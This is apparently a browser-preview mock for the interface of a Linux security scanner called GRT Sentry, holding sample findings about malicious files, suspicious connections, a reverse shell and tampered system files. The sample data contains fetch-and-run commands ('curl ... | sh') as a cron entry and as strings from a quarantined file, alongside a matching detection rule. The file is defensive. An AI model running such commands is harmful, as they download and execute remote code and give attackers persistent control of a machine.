// A stand-in for the Tauri runtime, so the interface can be opened in an
// ordinary browser with plausible data in it.
//
// Run it with scripts/preview-ui.sh, which injects it into a copy of src/.
// It is never part of a build: src/index.html does not reference it.
const now = Math.floor(Date.now() / 1000);

const status = {
  clean: false,
  last_scan: now - 120,
  files_checked: 1204,
  active_connections: 14,
  queued_files: 37,
  new_issues: 2,
  scan_id: 12,
  changes: 4,
  issues: [
    {
      id: "a", kind: "malicious_file", severity: "critical",
      title: "Malicious file: flagged by 34 engines", first_seen: now - 120, times_seen: 1, set_aside: false,
      location: "/home/user/Downloads/setup_installer.exe",
      detail: "34 of 71 engines call this file malicious. At this level it is not a difference of opinion between scanners.",
      actions: [
        { id: "quarantine", label: "Quarantine", destructive: false },
        { id: "delete", label: "Delete", destructive: true },
        { id: "trust", label: "Trust this file", destructive: false },
        { id: "ignore", label: "Set aside", destructive: false },
      ],
    },
    {
      id: "b", kind: "suspicious_connection", severity: "warning",
      title: "Connection to an address seen for the first time", first_seen: now - 120, times_seen: 1, set_aside: false,
      location: "node (pid 4821) to 185.220.101.7:9001",
      detail: "The address is announced from Amsterdam, Netherlands (52.37, 4.89). That is where the network routing the connection is registered, not where a person is.\nPort 9001 is not one of the ports everyday software normally uses.",
      actions: [
        { id: "close_connection", label: "Close connection", destructive: true },
        { id: "block_ip", label: "Block address", destructive: true },
        { id: "kill_process", label: "Stop process", destructive: true },
        { id: "trust", label: "Trust", destructive: false },
        { id: "ignore", label: "Set aside", destructive: false },
      ],
    },
    {
      id: "d", kind: "rule_match", severity: "critical",
      title: "Reverse shell, inside the archive", first_seen: now - 300000, times_seen: 6, set_aside: false,
      location: "/home/user/Downloads/tools.zip",
      detail: "Reverse shell, in tools/update.sh. Starts an interactive shell and connects it to a remote address, which hands control of this account to whoever is listening there.\nSHA-256 of that file: ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
      actions: [
        { id: "quarantine", label: "Quarantine", destructive: false },
        { id: "delete", label: "Delete", destructive: true },
        { id: "trust", label: "Trust this file", destructive: false },
        { id: "ignore", label: "Set aside", destructive: false },
      ],
    },
    {
      id: "e", kind: "package_mismatch", severity: "critical",
      title: "System program differs from its package: /usr/sbin/sshd",
      location: "/usr/sbin/sshd",
      detail: "It was installed by the package openssh-server, and its contents no longer match what the package put there.\n\nThe package manager can confirm it on its own:\n\n    sudo dpkg --verify openssh-server",
      actions: [
        { id: "update_baseline", label: "This was expected", destructive: false },
        { id: "ignore", label: "Set aside", destructive: false },
      ],
    },
    {
      id: "f", kind: "special_permission", severity: "critical",
      title: "/usr/bin/find gives root to anyone who runs it", first_seen: now - 900000, times_seen: 14, set_aside: true,
      location: "/usr/bin/find",
      detail: "/usr/bin/find carries set-user-ID root. It is a program that can be asked to start a shell or write any file, so with that bit anyone on this machine becomes root by running it.",
      actions: [
        { id: "trust", label: "Expected", destructive: false },
        { id: "ignore", label: "Set aside", destructive: false },
      ],
    },
    {
      id: "g", kind: "failed_login_attempts", severity: "warning",
      title: "Block the 2 addresses that keep trying to log in", first_seen: now - 120, times_seen: 1, set_aside: false,
      location: "Automatic response",
      detail: "These went over 10 failed logins in the last 24 hours:\n  185.220.101.33, 212 failures\n  45.155.205.9, 31 failures\n\nOne button blocks them all, with one password. Each block lifts after 24 hours, or sooner from the action log.",
      actions: [
        { id: "block_all", label: "Block for 24 hours", destructive: false },
        { id: "ignore", label: "Set aside", destructive: false },
      ],
    },
    {
      id: "c", kind: "module_unavailable", severity: "info",
      title: "No VirusTotal API key is set",
      location: "GRT Sentry",
      detail: "Files were checked against GRT Sentry's own rules only, and not against VirusTotal's engines.",
      actions: [{ id: "ignore", label: "Set aside", destructive: false }],
    },
  ],
};

const connections = Array.from({ length: 130 }, (_, i) => ({
  protocol: i % 3 === 0 ? "udp" : "tcp",
  local_addr: "192.168.1.20", local_port: 40000 + i,
  remote_addr: i % 4 === 0 ? "192.168.1.1" : `185.220.101.${i % 250}`,
  remote_port: [443, 80, 53, 9001][i % 4],
  state: "Established",
  pid: i % 5 === 0 ? null : 4800 + i,
  process_name: i % 5 === 0 ? null : ["firefox", "node", "curl", "thunderbird"][i % 4],
  location: i % 4 === 0 ? null : { lat: 52.37, lon: 4.89, city: "Amsterdam", country: "Netherlands", country_code: "NL" },
  is_new: i % 7 === 0, trusted: i % 11 === 0, private: i % 4 === 0, label: null,
}));

const responses = {
  quick_scan: status,
  full_scan: status,
  current_status: status,
  cancel_scan: null,
  list_connections: connections,
  list_quarantine: [{
    id: "q1", original_path: "/home/user/Downloads/dodgy.run",
    quarantine_path: "/home/user/.local/share/grt-sentry/quarantine/q1.bin",
    sha256: "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
    quarantined_at: now - 8000, reason: "flagged by 34 engines", original_mode: 493,
  }],
  list_action_log: [
    { id: 2, timestamp: now - 7000, action: "quarantine", target: "/home/user/Downloads/dodgy.run", reason: "flagged", reversible: true, reverted: false, description: "Quarantined /home/user/Downloads/dodgy.run" },
    { id: 1, timestamp: now - 9000, action: "block_ip", target: "185.220.101.7", reason: null, reversible: true, reverted: true, description: "Blocked 185.220.101.7" },
  ],
  list_allowlist: [{ sha256: "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad", label: "my own build", added_at: now - 90000 }],
  list_trusted_ips: [{ ip: "1.1.1.1", first_seen: now - 900000, last_seen: now, label: "resolver", trusted: true }],
  get_config: {
    api_key_set: true, api_key_hint: "…5678",
    scan_paths: ["/home/user/Downloads", "/home/user/Desktop", "/tmp"],
    max_file_size_mb: 100, deep_scan: false,
    skip_folders: [".git", "node_modules", ".cache", "__pycache__", ".venv"], check_packages: true, check_system: true,
    auto_quarantine: false, auto_quarantine_threshold: 10,
    vt_interval_seconds: 15, vt_budget_per_scan: 40, connection_refresh_seconds: 0, watch_folders: false,
    integrity_paths: ["/etc/passwd", "/etc/hosts"], auth_log_path: "/var/log/auth.log",
    failed_login_threshold: 5, auto_block: true, auto_block_after: 10, decoy: false, decoy_port: 2222, scan_on_startup: true, theme: "system",
  },
  system_info: {
    version: "1.0.0", system: "Linux",
    geoip_available: true, geoip_path: "/usr/share/grt-sentry/GeoLite2-City.mmdb",
    elevation_available: true, elevation_note: "pkexec", elevated: false,
    firewall_available: true, firewall_note: "nftables",
    database_path: "/home/user/.local/share/grt-sentry/sentry.db",
    config_path: "/home/user/.config/grt-sentry/config.toml",
    quarantine_path: "/home/user/.local/share/grt-sentry/quarantine",
    cached_files: 2519, rule_count: 24, rules_version: "3f9a1c0e7b2d4a61",
    own_rules_dir: "/home/user/.config/grt-sentry/rules", own_rule_files: 0,
    indicators_path: "/home/user/.config/grt-sentry/indicators.txt", indicator_count: 3, quarantined_files: 1,
    recent_scans: [{ timestamp: now - 120, files_checked: 1204, issues_found: 2 }],
    schedule: { installed: true, enabled: true, frequency: "daily", next_run: "Tue 03:00", supported: true },
    watched_folders: [], decoy_listening: null, confinement: "AppArmor, grt-sentry (enforce)",
    background_watch: { enabled: false, running: false },
    protections: [
      { name: "Confinement", on: true, detail: "AppArmor, grt-sentry (enforce)" },
      { name: "Network", on: true, detail: "Nothing leaves this computer: files are judged by the rules, the indicators and the hash lists, offline." },
      { name: "VirusTotal key", on: false, detail: "Not set: the offline checks are all there is." },
      { name: "Background watch", on: true, detail: "On: new files are checked as they arrive, and new connections as they open." },
      { name: "Scheduled scan", on: false, detail: "Off: scans run when you start one." },
    ],
  },
  list_scans: [
    { id: 12, timestamp: now - 120, files_checked: 1204, issues_found: 6 },
    { id: 11, timestamp: now - 86400, files_checked: 1190, issues_found: 4 },
    { id: 10, timestamp: now - 172800, files_checked: 1187, issues_found: 4 },
  ],
  scan_report: "GRT Sentry 1.0.0, scan of 2026-11-06 14:03\n\n1204 files checked. 5 things need attention, 2 of them new. 1 set aside, 1 notes.\n\nNeeds attention\n---------------\n\nCRITICAL  Malicious file: flagged by 34 engines\n          /home/user/Downloads/setup_installer.exe\n          new in this scan\n",
  compare_scans: {
    older: { id: 11, timestamp: now - 86400, files_checked: 1190, issues_found: 4 },
    newer: { id: 12, timestamp: now - 120, files_checked: 1204, issues_found: 6 },
    appeared: [
      { fingerprint: "a", kind: "malicious_file", severity: "critical", title: "Malicious file: flagged by 34 engines", location: "/home/user/Downloads/setup_installer.exe", detail: null, first_seen: now - 120, times_seen: 1, set_aside: false },
    ],
    gone: [
      { fingerprint: "z", kind: "suspicious_process", severity: "warning", title: "curl runs from a temporary folder", location: "curl (pid 3301)", detail: null, first_seen: now - 90000, times_seen: 3, set_aside: false },
    ],
    unchanged: 4,
    changes: [
      { kind: "startup", heading: "What starts by itself", lines: ["added: system cron:/etc/cron.d/update-check (curl -s http://203.0.113.9/x | sh)"] },
      { kind: "account", heading: "Accounts", lines: ["added: toor (uid 0, /bin/bash)"] },
      { kind: "package", heading: "Installed packages", lines: ["changed: openssl (3.0.13-1 before, 3.0.14-1 now)", "added: nmap (7.94)"] },
    ],
  },
  inspect_quarantined: {
    size: 48213, kind: "Linux program (ELF), 64-bit, x86-64", disguise: "The name ends in .pdf, but the contents say: Linux program (ELF), 64-bit, x86-64.",
    sha256: "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad", md5: "900150983cd24fb0d6963f7d28e17f72",
    entropy: 7.82, strings: ["/lib64/ld-linux-x86-64.so.2", "curl http://185.220.101.7/x | sh", "GLIBC_2.34"], strings_total: 3,
    notable: ["curl http://185.220.101.7/x | sh"],
    hits: [{ rule: "dropper_curl_pipe_shell", severity: "warning", title: "Downloads and runs a script", detail: "" }],
    capabilities: [
      { name: "Opens a shell for someone at the other end of a connection", evidence: ["socket", "connect", "dup2", "sh -i"], ordinary: false },
      { name: "Starts itself when the computer or the session starts", evidence: ["crontab"], ordinary: false },
      { name: "Uses the network", evidence: ["socket", "connect"], ordinary: true },
    ],
    members: 0, unchecked: [],
  },
  read_capture: {
    packets: 18233, other: 41, flow_count: 64, note: null, added: 1,
    flows: [
      { from: "192.168.1.20", to: "185.220.101.7", protocol: "tcp", port: 443, packets: 812, bytes: 1203311, first: now - 4000, last: now - 3000, indicator: "known command server", flagged: "185.220.101.7" },
      { from: "192.168.1.20", to: "1.1.1.1", protocol: "udp", port: 53, packets: 120, bytes: 14210, first: now - 4000, last: now - 3000, indicator: null, flagged: null },
    ],
  },
  export_evidence: "Saved to /home/user/grt-sentry-evidence-2026-11-06.zip, with one file encrypted as infected.",
  export_quarantine_evidence: "Saved to /home/user/grt-sentry-evidence-2026-11-06.zip, with one file encrypted as infected.",
  export_report: "Saved to /home/user/grt-sentry-report-2026-11-06.txt.",
  export_comparison: "Saved to /home/user/grt-sentry-changes-2026-11-06.txt.",
  list_hash_lists: [{ id: 1, name: "full_sha256.txt", imported_at: now - 86400, count: 1048576 }],
  list_vuln_lists: [{ id: 1, name: "Debian all.zip", imported_at: now - 3 * 86400, count: 48213 }],
  import_hash_list: "1048576 hashes imported. Every scan from now on compares files with them.",
  close_connection: "The connection to 185.220.101.7:443 is closed.",
  block_address: "185.220.101.7 is blocked.",
  resolve_issue: "Done.",
  set_background_watch: { enabled: true, running: true },
  set_config: null,
};

window.__TAURI__ = {
  core: {
    invoke: (name, args) => {
      window.__calls = window.__calls || [];
      window.__calls.push([name, args]);
      if (name === "set_config") return Promise.resolve(responses.get_config);
      return Promise.resolve(responses[name] === undefined ? null : responses[name]);
    },
  },
  event: { listen: () => Promise.resolve(() => {}) },
  dialog: {
    open: () => Promise.resolve(window.__open || null),
    save: (options) => Promise.resolve(`/home/user/${options.defaultPath}`),
    ask: () => Promise.resolve(true),
    message: () => Promise.resolve(),
  },
};
